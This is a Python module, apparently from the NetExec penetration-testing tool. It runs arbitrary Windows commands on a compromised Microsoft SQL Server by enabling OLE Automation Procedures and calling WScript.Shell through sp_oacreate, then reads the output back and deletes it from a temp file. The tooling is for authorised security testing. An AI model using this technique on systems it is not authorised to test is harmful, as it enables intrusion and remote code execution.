from nxc.helpers.misc import gen_random_string


class OLEEXEC:
    def __init__(self, mssql):
        self.mssql = mssql
        self.mssql_conn = mssql.conn
        self.logger = mssql.logger
        self.output_path = f"c:\\Windows\\Temp\\{gen_random_string(8)}.log"

    def run_query(self, query, error):
        self.logger.debug(f"Attempting to execute query: {query}")
        rows = self.mssql_conn.sql_query(query)
        if self.mssql_conn.lastError:
            self.logger.fail(f"{error}: {self.mssql_conn.lastError}")
        return rows

    def execute(self, command, get_output):
        escaped_command = command.replace("'", "''")
        escaped_output = self.output_path.replace("'", "''")
        output = ""

        self.mssql.backup_and_enable("advanced options")
        self.mssql.backup_and_enable("Ole Automation Procedures")

        try:
            self.run_query(f"""
            DECLARE @shell INT;
            EXEC sp_oacreate 'WScript.Shell', @shell OUT;
            EXEC sp_oamethod @shell, 'Run', NULL, 'cmd.exe /c "{escaped_command}" > {escaped_output}', 0, 1;
            EXEC sp_oadestroy @shell;
            """, "Error running command via OLE automation")

            if get_output:
                output = self.read_output(escaped_output)
        finally:
            self.cleanup(escaped_output)
            self.mssql.restore("Ole Automation Procedures")
            self.mssql.restore("advanced options")

        return output

    def read_output(self, escaped_output):
        raw = self.run_query(f"""
        DECLARE @fso INT, @file INT, @line VARCHAR(8000), @result VARCHAR(MAX), @eof INT;
        SET @result = '';

        EXEC sp_OACreate 'Scripting.FileSystemObject', @fso OUT;
        EXEC sp_OAMethod @fso, 'OpenTextFile', @file OUT, '{escaped_output}', 1;

        WHILE 1=1
        BEGIN
            EXEC sp_OAGetProperty @file, 'AtEndOfStream', @eof OUT;
            IF @eof = 1 BREAK;
            EXEC sp_OAMethod @file, 'ReadLine', @line OUT;
            SET @result = @result + ISNULL(@line, '') + CHAR(10);
        END;

        EXEC sp_OAMethod @fso, 'Close', NULL;
        EXEC sp_OADestroy @file;
        EXEC sp_OADestroy @fso;

        SELECT @result;
        """, "Error reading command output")

        self.logger.debug(f"Raw results from query: {raw}")
        if raw and raw[0]:
            val = next(iter(raw[0].values()))
            if isinstance(val, bytes):
                return val.decode("cp850").strip()
            if val is not None:
                return str(val).strip()
        return ""

    def cleanup(self, escaped_output):
        delete_query = f"""
        DECLARE @fso INT;
        EXEC sp_OACreate 'Scripting.FileSystemObject', @fso OUT;
        EXEC sp_OAMethod @fso, 'DeleteFile', NULL, '{escaped_output}';
        EXEC sp_OADestroy @fso;
        """
        self.logger.debug(f"Attempting to execute query: {delete_query}")
        self.mssql_conn.sql_query(delete_query)
        if self.mssql_conn.lastError:
            self.logger.debug(f"Error while deleting '{self.output_path}': {self.mssql_conn.lastError}")
